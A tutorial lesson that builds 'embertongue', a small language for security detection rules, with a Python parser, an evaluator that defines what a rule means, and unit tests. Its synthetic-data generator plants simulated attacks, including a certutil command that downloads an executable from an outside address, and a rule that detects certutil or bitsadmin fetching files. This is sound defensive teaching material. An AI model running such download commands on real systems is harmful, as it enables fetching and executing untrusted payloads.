---
title: "F3.1: One rule, one meaning"
group: "Level 3: Engine (embertongue)"
summary: Invent a small language for detection rules, read it into a tree with error messages that point at the mistake, and write down exactly what a rule means.
decks: [sql, kql]
labs: [linux-pipes-and-text]
tags: [sql, kql, mongodb, python, blue-team]
---
## What you'll build

A company buys another one. Now there's PostgreSQL on one side, Microsoft Sentinel with its KQL on the other, and somewhere a MongoDB full of events. The same attack has to be found in all three. Three people translate the rule by hand, and half a year later nobody knows whether the three still say the same.

**embertongue** ends that. You write a rule once, and it's translated:

```text
$ cat rules/admin-from-outside.rule
rule: admin-from-outside
title: An administrator logs in from outside of the company
severity: high
find: kind == "login_ok" and user startswith "adm-"
      and source is there
      and not source within "10.0.0.0/8"
$ python -m embertongue check rules/*.rule
ok  admin-from-outside: An administrator logs in from outside of the company
ok  odd-download: A Windows tool that isn't a browser fetches a file
$ python -m embertongue find rules/admin-from-outside.rule day.jsonl
   54  04:01:44  kind=login_ok  user=Adm-Root  host=vpn-1  source=198.51.100.23
1 events
```

In this lesson there's no database at all. First comes the question that everything else hangs on: **what does a rule mean?**

## What you'll learn

- Designing a small language: what goes in, and what stays out
- A tree instead of text
- Error messages that show the place
- A judge: code that's slow, simple, and right

## Before you start

You need Python 3.11 or newer, and the languages from [the SQL](/tracks/sql-foundations), [KQL](/tracks/kql-hunting) and [NoSQL tracks](/tracks/nosql-foundations), about as far as the first five lessons of each.

```bash
mkdir embertongue && cd embertongue
python3 -m venv .venv && source .venv/bin/activate
# copy the files from the end of this lesson, then:
python lab/world.py > day.jsonl
```

`lab/world.py` invents one day in a company with 300 people: 4,617 events, and four attacks hidden among them.

## Step 1: what an event looks like

```python
FIELDS = {"kind": str, "user": str, "host": str, "source": str, "command": str, "port": int, "bytes": int}
MOST = 2**40  # big enough for a terabyte, and small enough that a sum fits everywhere
```

Seven fields, and each is either text or a whole number. Any of them can be missing. `clean` makes sure of the rest, and it makes four decisions that look petty:

- **Empty text means "missing".** In KQL, text can't be null, only empty. So a language for all three can't tell the two apart.
- **Times are cut to whole milliseconds.** MongoDB can't store more, and PostgreSQL can. The same event would have two times.
- **Numbers go from 0 to 2^40.** That's a terabyte. The sum of a few million of them still fits everywhere.
- **No zero bytes and no half characters.** PostgreSQL can't store them.

This is how it goes when something has to run on several systems. **You can only promise what the weakest of them can do.** It's better to say so at the door than to find out later.

## Step 2: a language that leaves things out

```text
rule: odd-download
title: A Windows tool that isn't a browser fetches a file
severity: high
find: kind == "process" and command contains "http"
      and (command startswith "certutil" or command startswith "bitsadmin")
```

| Part | What there is |
|---|---|
| Text | `==`, `!=`, `contains`, `startswith`, `endswith`, `in ("a", "b")` |
| Numbers | `==`, `!=`, `<`, `<=`, `>`, `>=`, `in (1, 2)` |
| Addresses | `source within "10.0.0.0/8"` |
| Everything | `is missing`, `is there`, `and`, `or`, `not`, brackets |

What isn't there matters just as much. There are no regular expressions, because the three databases have three dialects of them, and the same pattern finds different things. Nor is there a "write your own SQL here". The first rule that used it would run in one place only.

## Step 3: from text to a tree

`not a or b and c` can be read in several ways, and only one of them is right. A **tree** settles that once:

```text
        or
       /  \
     not   and
      |   /   \
      a  b     c
```

Each kind of node is a small class. Reading is done by one function per level, from loose to tight:

```python
# From loose to tight: or, and, not, one comparison. Each level asks the one below for its parts.
def any_of(self) -> Node:
    parts = [self.all_of()]
    while self.next("or"):
        parts.append(self.all_of())
    return parts[0] if len(parts) == 1 else Or(tuple(parts))

def all_of(self) -> Node:
    parts = [self.negated()]
    while self.next("and"):
        parts.append(self.negated())
    return parts[0] if len(parts) == 1 else And(tuple(parts))

def negated(self) -> Node:
    if self.next("not"):
        return Not(self.negated())
    if self.next("("):
        node = self.any_of()
        self.need(")")
        return node
    return self.comparison()
```

`any_of` asks for things that are joined with `and`, and `all_of` for things that may have a `not` in front. So `and` holds tighter than `or`, without a table of priorities anywhere.

Two things disappear along the way. `!=` becomes `Not(Compare(... "=="))`, and `is there` becomes `Not(Missing(...))`. **Every kind of node that you don't have is one that you don't have to translate three times.**

> [!NOTE]
> If you want to know more about reading languages, [the compiler track](/tracks/compilers) builds up to a whole programming language this way.

## Step 4: say where it hurts

```text
$ python -m embertongue check port.rule
embertongue: port.rule: expected a whole number
    kind == "process" and port == "80"
                                  ^
$ python -m embertongue check name.rule
embertongue: name.rule: expected a field: kind, user, host, source, command, port, bytes
    usr == "anna"
    ^
```

Each piece of the text remembers where it began. That's all it takes. The one with the wrong name is worth a second look: a typing error in a field is the most common mistake in rules. In MongoDB, a field that doesn't exist is simply missing everywhere. The rule runs for a year, finds nothing, and everybody's pleased.

## Step 5: the judge

Now for the heart of it. What does `not user == "anna"` mean for an event that has no user? You could argue for yes, for no, and for "don't know". The databases do too, and we'll see all three answers. So we decide:

```python
def holds(node: Node, event: dict) -> bool:
    """Is it true for this event? There's only yes and no. A missing value makes every comparison a no."""
    match node:
        case And(parts):
            return all(holds(part, event) for part in parts)
        case Or(parts):
            return any(holds(part, event) for part in parts)
        case Not(part):
            return not holds(part, event)
    have = small(event[node.left.name])
    if isinstance(node, Missing):
        return have is None
    if have is None:
        return False
```

> **A comparison with something that's missing is false. `not` turns a yes into a no and a no into a yes. There's nothing else.**

It follows that `user != "anna"` finds events without a user. For somebody who hunts attackers that's the better way round: they see an event too many, and not one too few.

The second decision is about capital letters. Attackers write `CertUtil.exe`, so text is compared without regard to case. But what's the small form of `İ`? In Turkish it's `i`. Python makes two characters of it, and each database has an opinion of its own. So:

```python
SMALL = str.maketrans(string.ascii_uppercase, string.ascii_lowercase)
IPV4 = re.compile(r"(?:(?:25[0-5]|2[0-4][0-9]|1[0-9][0-9]|[1-9]?[0-9])(?:\.(?!$)|$)){4}")


def small(value):
    """Text is compared without regard to A or a. Only for A to Z: beyond that, languages and databases disagree."""
    return value.translate(SMALL) if isinstance(value, str) else value
```

A to Z, and nothing else. `É` and `é` are different. That's a loss, and it's written down, and it's the same everywhere.

This file is the **judge**. It's far too slow for real data. It has no index and no tricks, and you can check it by reading it. In the next lessons, the databases are measured against it.

```text
$ python -m unittest 2>&1 | tail -3
Ran 9 tests in 0.003s

OK
```

## Practice

**1.** What do these two find for an event without a port: `not port < 1024`, and `port >= 1024`?

:::answer
The first one finds it and the second one doesn't. `port < 1024` is false, so its opposite is true. `port >= 1024` is a comparison with something missing, so it's false. In school the two are the same. As soon as something can be missing, they aren't. That's worth a line in the manual of the language.
:::

**2.** Add `user is "anna"` as another way to say `user == "anna"`. Which files do you have to change?

:::hint
Look at what `comparison` does after the word `is`.
:::

:::solution
Only `parse.py`. In `comparison`, replace the line `self.need("there")` and the one after it:

```python
            if self.next("there"):
                return Not(Missing(left))
            return Compare(left, "==", self.value(kind))
```

It makes a tree that's already known, so the judge and all three translations understand it without a change.
:::

**3.** Somebody wants `command matches "certutil.*http"`. How could you help them without regular expressions?

:::answer
`command contains "certutil" and command contains "http"` finds nearly the same. It loses the order: it'd also find `http... certutil`. If the order matters often enough, add an operator of your own, such as `command contains "certutil" then "http"`. You can define that exactly and translate it exactly. You can't do that with "whatever a regular expression means here".
:::

## The files

:::solution .gitignore
```text
__pycache__/
day.jsonl
new/
```
:::

:::solution rules/admin-from-outside.rule
```text
rule: admin-from-outside
title: An administrator logs in from outside of the company
severity: high
find: kind == "login_ok" and user startswith "adm-"
      and source is there
      and not source within "10.0.0.0/8"
```
:::

:::solution rules/odd-download.rule
```text
rule: odd-download
title: A Windows tool that isn't a browser fetches a file
severity: high
find: kind == "process" and command contains "http"
      and (command startswith "certutil" or command startswith "bitsadmin")
```
:::

`embertongue/__init__.py` is empty.

:::solution embertongue/__main__.py
```python
"""python -m embertongue check RULE... | find RULE EVENTS.jsonl"""

import sys

from . import events
from .parse import RuleError
from .rule import load, run


def main(command: str = "", *args: str) -> None:
    match command, args:
        case "check", [_, *_]:
            for path in args:
                rule = load(path)
                print(f"ok  {rule.name}: {rule.title}")
        case "find", [path, data]:
            stored = {event["id"]: event for event in events.load(data)}
            found = run(load(path), list(stored.values()))
            for number in found[:10]:
                event = stored[number]
                rest = "  ".join(
                    f"{name}={value}" for name, value in event.items() if name not in ("id", "at") and value is not None
                )
                print(f"{number:>5}  {event['at']:%H:%M:%S}  {rest}")
            print(f"{len(found)} events")
        case _:
            sys.exit(__doc__)


try:
    main(*sys.argv[1:])
except (RuleError, ValueError, OSError) as err:
    sys.exit(f"embertongue: {err}")
```
:::

:::solution embertongue/events.py
```python
"""What an event looks like, and how one gets in. All three databases are filled with what comes out of `clean`."""

import json
from datetime import datetime, timedelta, timezone
from pathlib import Path

FIELDS = {"kind": str, "user": str, "host": str, "source": str, "command": str, "port": int, "bytes": int}
MOST = 2**40  # big enough for a terabyte, and small enough that a sum fits everywhere


def clean(event: dict) -> dict:
    """One event with exactly our fields. A field that isn't there is None. Empty text means the same."""
    result = {"id": int(event["id"]), "at": moment(event["at"])}
    for name, kind in FIELDS.items():
        value = event.get(name)
        if value is None or value == "":
            result[name] = None
        elif type(value) is not kind:
            raise ValueError(f"{name} has to be {'text' if kind is str else 'a whole number'}")
        elif kind is int and not 0 <= value <= MOST:
            raise ValueError(f"{name} has to be from 0 to {MOST}")
        elif kind is str and any(char == "\0" or "\ud800" <= char <= "\udfff" for char in value):
            raise ValueError(f"{name} has something in it that isn't a character")
        else:
            result[name] = value
    return result


def moment(text: str | datetime) -> datetime:
    """A time in UTC, in whole milliseconds. Not every database can store more."""
    at = datetime.fromisoformat(text) if isinstance(text, str) else text
    if at.tzinfo is None:
        raise ValueError("a time needs a time zone")
    at = at.astimezone(timezone.utc)
    return at - timedelta(microseconds=at.microsecond % 1000)


def load(path: str | Path) -> list[dict]:
    with open(path, encoding="utf-8") as file:
        return [clean(json.loads(line)) for line in file]
```
:::

:::solution embertongue/meaning.py
```python
"""What a rule means. This is the judge: slow, simple, and short enough to check by reading it."""

import ipaddress
import re
import string

from .tree import And, Compare, Missing, Node, Not, OneOf, Or, Within

SMALL = str.maketrans(string.ascii_uppercase, string.ascii_lowercase)
IPV4 = re.compile(r"(?:(?:25[0-5]|2[0-4][0-9]|1[0-9][0-9]|[1-9]?[0-9])(?:\.(?!$)|$)){4}")


def small(value):
    """Text is compared without regard to A or a. Only for A to Z: beyond that, languages and databases disagree."""
    return value.translate(SMALL) if isinstance(value, str) else value


def holds(node: Node, event: dict) -> bool:
    """Is it true for this event? There's only yes and no. A missing value makes every comparison a no."""
    match node:
        case And(parts):
            return all(holds(part, event) for part in parts)
        case Or(parts):
            return any(holds(part, event) for part in parts)
        case Not(part):
            return not holds(part, event)
    have = small(event[node.left.name])
    if isinstance(node, Missing):
        return have is None
    if have is None:
        return False
    match node:
        case OneOf(_, values):
            return have in {small(value) for value in values}
        case Within(_, net):
            return bool(IPV4.fullmatch(have)) and ipaddress.IPv4Address(have) in ipaddress.IPv4Network(net)
        case Compare(_, op, right):
            right = small(right)
            match op:
                case "==":
                    return have == right
                case "<":
                    return have < right
                case "<=":
                    return have <= right
                case ">":
                    return have > right
                case ">=":
                    return have >= right
                case "contains":
                    return right in have
                case "startswith":
                    return have.startswith(right)
                case "endswith":
                    return have.endswith(right)
    raise TypeError(node)
```
:::

:::solution embertongue/parse.py
```python
"""From text to a tree, with a message that points at the place when something's wrong."""

import ipaddress
import json
import re

from .events import FIELDS, MOST
from .tree import And, Compare, Field, Missing, Node, Not, OneOf, Or, Within

TOKEN = re.compile(
    r"""\s*(?:(?P<text>"(?:[^"\\]|\\.)*")|(?P<number>\d+)|(?P<word>[a-z_]+)|(?P<sign>==|!=|<=|>=|[<>(),]))"""
)
TEXT_OPS = {"==", "!=", "contains", "startswith", "endswith"}
NUMBER_OPS = {"==", "!=", "<", "<=", ">", ">="}


class RuleError(Exception):
    def __init__(self, message: str, text: str = "", place: int = 0) -> None:
        super().__init__(f"{message}\n    {text}\n    {' ' * place}^" if text else message)


class Parser:
    def __init__(self, text: str) -> None:
        self.text, self.at, self.tokens = " ".join(text.split("\n")), 0, []
        place = 0
        while self.text[place:].strip():
            found = TOKEN.match(self.text, place)
            if not found:
                place += len(self.text[place:]) - len(self.text[place:].lstrip())
                raise RuleError("I can't read this", self.text, place)
            self.tokens.append((found.lastgroup, found[found.lastgroup], found.start(found.lastgroup)))
            place = found.end()
        self.tokens.append(("end", "the end", len(self.text)))

    def wrong(self, message: str, back: int = 0) -> RuleError:
        return RuleError(message, self.text, self.tokens[self.at - back][2])

    def next(self, *wanted: str) -> bool:
        """Is this the next token? Then step over it."""
        if self.tokens[self.at][0] in ("word", "sign") and self.tokens[self.at][1] in wanted:
            self.at += 1
            return True
        return False

    def need(self, wanted: str) -> None:
        if not self.next(wanted):
            raise self.wrong(f"expected {wanted!r}, and found {self.tokens[self.at][1]!r}")

    def whole(self) -> Node:
        node = self.any_of()
        if self.tokens[self.at][0] != "end":
            raise self.wrong("expected 'and', 'or' or the end")
        return node

    # From loose to tight: or, and, not, one comparison. Each level asks the one below for its parts.
    def any_of(self) -> Node:
        parts = [self.all_of()]
        while self.next("or"):
            parts.append(self.all_of())
        return parts[0] if len(parts) == 1 else Or(tuple(parts))

    def all_of(self) -> Node:
        parts = [self.negated()]
        while self.next("and"):
            parts.append(self.negated())
        return parts[0] if len(parts) == 1 else And(tuple(parts))

    def negated(self) -> Node:
        if self.next("not"):
            return Not(self.negated())
        if self.next("("):
            node = self.any_of()
            self.need(")")
            return node
        return self.comparison()

    def comparison(self) -> Node:
        left, kind = self.left()
        if self.next("is"):
            if self.next("missing"):
                return Missing(left)
            self.need("there")
            return Not(Missing(left))
        if self.next("in"):
            self.need("(")
            values = [self.value(kind)]
            while self.next(","):
                values.append(self.value(kind))
            self.need(")")
            return OneOf(left, tuple(values))
        if kind is str and self.next("within"):
            return Within(left, self.net())
        ops = TEXT_OPS if kind is str else NUMBER_OPS
        if not self.next(*ops):
            raise self.wrong(f"expected one of {', '.join(sorted(ops))}")
        op = self.tokens[self.at - 1][1]
        right = self.value(kind)
        return Not(Compare(left, "==", right)) if op == "!=" else Compare(left, op, right)

    def left(self) -> tuple[Field, type]:
        group, text, _ = self.tokens[self.at]
        if group != "word" or text not in FIELDS:
            raise self.wrong(f"expected a field: {', '.join(FIELDS)}")
        self.at += 1
        return Field(text), FIELDS[text]

    def value(self, kind: type) -> str | int:
        group, text, _ = self.tokens[self.at]
        if (group, kind) not in (("text", str), ("number", int)):
            raise self.wrong("expected text in double quotes" if kind is str else "expected a whole number")
        self.at += 1
        if kind is int:
            if int(text) > MOST:
                raise self.wrong(f"the largest number is {MOST}", back=1)
            return int(text)
        try:
            value = json.loads(text, strict=False)
            value.encode()
        except ValueError:
            raise self.wrong("this text has a broken escape in it", back=1) from None
        if not value or "\0" in value:
            raise self.wrong("empty text is the same as missing: say 'is missing'", back=1)
        return value

    def net(self) -> str:
        text = self.value(str)
        try:
            return str(ipaddress.IPv4Network(text))
        except ValueError:
            raise self.wrong('expected a network such as "10.0.0.0/8"', back=1) from None


def parse(text: str) -> Node:
    return Parser(text).whole()
```
:::

:::solution embertongue/rule.py
```python
"""A rule file: `name: value` on each line. A line that begins with a space belongs to the one before."""

from dataclasses import dataclass
from pathlib import Path

from .meaning import holds
from .parse import RuleError, parse
from .tree import Node

SEVERITIES = ("low", "medium", "high")


@dataclass(frozen=True)
class Rule:
    name: str
    title: str
    severity: str
    find: Node


def read(text: str) -> Rule:
    parts: dict[str, str] = {}
    last = ""
    for line in text.split("\n"):
        if not line.strip() or line.startswith("#"):
            continue
        if line[0].isspace() and last:
            parts[last] += " " + line.strip()
            continue
        last, colon, value = line.partition(":")
        if not colon or last in parts:
            raise RuleError(f"{line!r}: expected 'name: value', and each name once")
        parts[last] = value.strip()
    missing = {"rule", "title", "severity", "find"} - parts.keys()
    unknown = parts.keys() - {"rule", "title", "severity", "find"}
    if missing or unknown:
        raise RuleError(
            "; ".join(
                f"{word}: {', '.join(sorted(names))}"
                for word, names in (("missing", missing), ("unknown", unknown))
                if names
            )
        )
    if parts["severity"] not in SEVERITIES:
        raise RuleError(f"severity has to be one of {', '.join(SEVERITIES)}")
    return Rule(parts["rule"], parts["title"], parts["severity"], parse(parts["find"]))


def load(path: str | Path) -> Rule:
    try:
        return read(Path(path).read_text(encoding="utf-8"))
    except RuleError as err:
        raise RuleError(f"{path}: {err}") from None


def run(rule: Rule, events: list[dict]) -> list[int]:
    """The ids of the events that the rule finds."""
    return sorted(event["id"] for event in events if holds(rule.find, event))
```
:::

:::solution embertongue/tree.py
```python
"""A condition as a tree. The parser builds it, and everything else walks over it."""

from dataclasses import dataclass


@dataclass(frozen=True)
class Field:
    name: str


@dataclass(frozen=True)
class Compare:
    left: Field
    op: str  # ==  <  <=  >  >=  contains  startswith  endswith
    right: str | int


@dataclass(frozen=True)
class OneOf:
    left: Field
    values: tuple[str | int, ...]


@dataclass(frozen=True)
class Within:
    left: Field
    net: str  # 10.0.0.0/8


@dataclass(frozen=True)
class Missing:
    left: Field


@dataclass(frozen=True)
class Not:
    part: "Node"


@dataclass(frozen=True)
class And:
    parts: tuple["Node", ...]


@dataclass(frozen=True)
class Or:
    parts: tuple["Node", ...]


Node = Compare | OneOf | Within | Missing | Not | And | Or


def show(node: Node) -> str:
    """The tree as text again. Parsing it gives the same tree."""
    import json

    def value(v: str | int) -> str:
        return json.dumps(v, ensure_ascii=False)

    def inner(part: Node) -> str:
        return f"({show(part)})" if isinstance(part, And | Or) else show(part)

    match node:
        case Compare(left, op, right):
            return f"{left.name} {op} {value(right)}"
        case OneOf(left, values):
            return f"{left.name} in ({', '.join(map(value, values))})"
        case Within(left, net):
            return f"{left.name} within {value(net)}"
        case Missing(left):
            return f"{left.name} is missing"
        case Not(part):
            return f"not {inner(part)}"
        case And(parts):
            return " and ".join(map(inner, parts))
        case Or(parts):
            return " or ".join(map(inner, parts))
```
:::

:::solution tests/__init__.py
```python
from datetime import datetime, timedelta, timezone

from embertongue.events import clean

START = datetime(2026, 12, 14, 10, tzinfo=timezone.utc)


def event(number: int = 1, seconds: float = 0, **rest) -> dict:
    return clean({"id": number, "at": START + timedelta(seconds=seconds), **rest})
```
:::

:::solution tests/test_language.py
```python
import unittest

from embertongue.events import clean, moment
from embertongue.meaning import holds
from embertongue.parse import RuleError, parse
from embertongue.rule import read
from embertongue.tree import And, Compare, Field, Not, Or, show

from . import event

A, B, C = (Compare(Field("port"), "==", n) for n in (1, 2, 3))


class Reading(unittest.TestCase):
    def test_and_binds_tighter_than_or_and_not_tightest(self):
        self.assertEqual(parse("port == 1 or port == 2 and port == 3"), Or((A, And((B, C)))))
        self.assertEqual(parse("(port == 1 or port == 2) and port == 3"), And((Or((A, B)), C)))
        self.assertEqual(parse("not port == 1 and port == 2"), And((Not(A), B)))

    def test_shown_and_read_again_it_is_the_same(self):
        for text in (
            'user contains "a\\"b\\\\n" or not (port in (1, 2) and user is missing)',
            'source within "10.0.0.0/8" and (host endswith "é" or host is there)',
        ):
            self.assertEqual(parse(show(parse(text))), parse(text))

    def test_mistakes_are_shown_where_they_are(self):
        for text, message, place in (
            ("prot == 1", "expected a field", 0),
            ('port == "1"', "whole number", 8),
            ("port == 1 port", "expected 'and'", 10),
            ('user == ""', "is missing", 8),
            ("user = 1", "can't read", 5),
            ("(port == 1", r"expected '\)'", 10),
            ('source within "10.0.0.1/8"', "network", 14),
            ("user < 5", "expected one of", 5),
            ('user == "\\ud800"', "broken escape", 8),
        ):
            with self.subTest(text), self.assertRaisesRegex(RuleError, message) as caught:
                parse(text)
            self.assertEqual(str(caught.exception).split("\n")[-1], " " * (4 + place) + "^")

    def test_a_rule_file(self):
        rule = read("# hello\nrule: r\ntitle: a: b\nseverity: low\nfind: port == 1\n  or port == 2\n")
        self.assertEqual((rule.title, rule.find), ("a: b", Or((A, B))))
        for text in "rule: r", "rule: r\nrule: r", "nonsense", "rule: r\ntitle: t\nseverity: red\nfind: port == 1":
            with self.assertRaises(RuleError):
                read(text)


class Meaning(unittest.TestCase):
    def check(self, text: str, want: bool, **fields) -> None:
        self.assertIs(holds(parse(text), event(**fields)), want, f"{text} for {fields}")

    def test_missing_is_never_equal_and_not_just_turns_it_round(self):
        self.check('user == "anna"', False)
        self.check('user != "anna"', True)
        self.check("port < 10", False)
        self.check("not port < 10", True)
        self.check("user is missing", True, user="")

    def test_text_ignores_case_from_a_to_z_and_nothing_else(self):
        self.check('user == "ANNA"', True, user="anna")
        self.check('user in ("x", "Anna")', True, user="aNNA")
        self.check('user == "É"', False, user="é")
        self.check('command contains "HTTP"', True, command="see https://x")
        self.check('user endswith "longer than it"', False, user="it")

    def test_networks(self):
        self.check('source within "10.0.0.0/8"', True, source="10.255.0.1")
        for odd in "11.0.0.1", "10.0.0.256", "10.0.0", "010.0.0.1", "10.0.0.1 ", "10.0.0.1\n", "::ffff:10.0.0.1", "n/a":
            self.check('source within "10.0.0.0/8"', False, source=odd)
        self.check('source within "0.0.0.0/0"', True, source="203.0.113.7")


class Cleaning(unittest.TestCase):
    def test_bad_values_are_refused(self):
        for bad in (
            {"port": "80"},
            {"port": -1},
            {"port": True},
            {"user": 5},
            {"user": "a\0"},
            {"user": "\ud800"},
            {"bytes": 2**41},
        ):
            with self.assertRaises(ValueError, msg=bad):
                event(**bad)

    def test_times_are_utc_and_whole_milliseconds(self):
        self.assertEqual(moment("2026-12-14T12:00:00.123987+02:00").isoformat(), "2026-12-14T10:00:00.123000+00:00")
        with self.assertRaises(ValueError):
            clean({"id": 1, "at": "2026-12-14T12:00:00"})
```
:::

:::solution lab/world.py
```python
"""One invented day in a company with 300 people, and four attacks in it. Run it with: python lab/world.py > day.jsonl"""

import json
import random
from datetime import datetime, timedelta, timezone

DAY = datetime(2026, 12, 14, tzinfo=timezone.utc)
dice = random.Random(2026)
events = []


def add(seconds: float, kind: str, **rest) -> None:
    at = DAY + timedelta(milliseconds=int(seconds * 1000))
    events.append({"at": at.isoformat(timespec="milliseconds"), "kind": kind, **rest})


def office() -> float:
    """A moment during the day. Most of them are around noon."""
    return min(max(dice.gauss(12.5, 3), 0), 23.9) * 3600


people = [
    f"{name}{n}"
    for n in range(1, 31)
    for name in ("anna", "ben", "Carla", "dmitri", "eun-ji", "farah", "goran", "hana", "ivo", "Jamal")
]
for person in people:
    home = {"host": f"ws-{people.index(person):03}", "source": f"10.20.{dice.randrange(8)}.{dice.randrange(1, 255)}"}
    for _ in range(dice.randrange(2, 7)):
        when = office()
        for _ in range(dice.choice([0, 0, 0, 0, 1, 1, 2])):
            add(when - dice.uniform(3, 20), "login_failed", user=person, **home)
        add(when, "login_ok", user=dice.choice([person, person.upper()]), **home)
    for _ in range(dice.randrange(3, 9)):
        program = dice.choice(
            [
                "outlook.exe",
                "excel.exe /e",
                "Teams.exe",
                "chrome.exe https://intranet.example",
                "certutil -verify cert.pem",
            ]
        )
        add(office(), "process", user=person, host=home["host"], command=program)
    for _ in range(dice.randrange(2, 6)):
        add(
            office(),
            "network",
            host=home["host"],
            source=home["source"],
            port=443,
            bytes=int(dice.lognormvariate(12, 2)),
        )
for n in range(40):  # sensors that leave something out
    add(office(), dice.choice(["login_failed", "login_ok"]), user=dice.choice([None, "", "adm-backup"]), host="vpn-1")

for n in range(14):  # one address tries one password on many names
    add(3 * 3600 + n * 16.5, "login_failed", user=people[n * 7], host="vpn-1", source="203.0.113.45")
for n in range(25):  # one address tries many passwords on one name
    add(4 * 3600 + n * 4, "login_failed", user="Adm-Root", host="vpn-1", source="198.51.100.23")
add(4 * 3600 + 104, "login_ok", user="Adm-Root", host="vpn-1", source="198.51.100.23")
add(
    4 * 3600 + 300,
    "process",
    user="adm-root",
    host="srv-files",
    command='CertUtil.exe -urlcache -f "http://198.51.100.23/t.txt" t.exe',
)
for n in range(12):  # and takes a lot of data out, a bit at a time
    add(4 * 3600 + 900 + n * 40, "network", host="SRV-files", source="10.20.0.5", port=443, bytes=400_000_000 + n)

events.sort(key=lambda event: event["at"])
for number, event in enumerate(events, 1):
    print(json.dumps({"id": number, **{key: value for key, value in event.items() if value is not None}}))
```
:::

## Self-check

> [!CHECK]
> - Why is empty text the same as missing in this language?
> - Why does `!=` not get a node of its own in the tree?
> - What makes the judge trustworthy, although it's slow?
> - Why does the language know only A to Z when it ignores case?

## Checkpoint

You have a language with one meaning, and a judge who knows it. In F3.2 the first translation comes: SQL. You'll see that its idea of "not" is a different one.
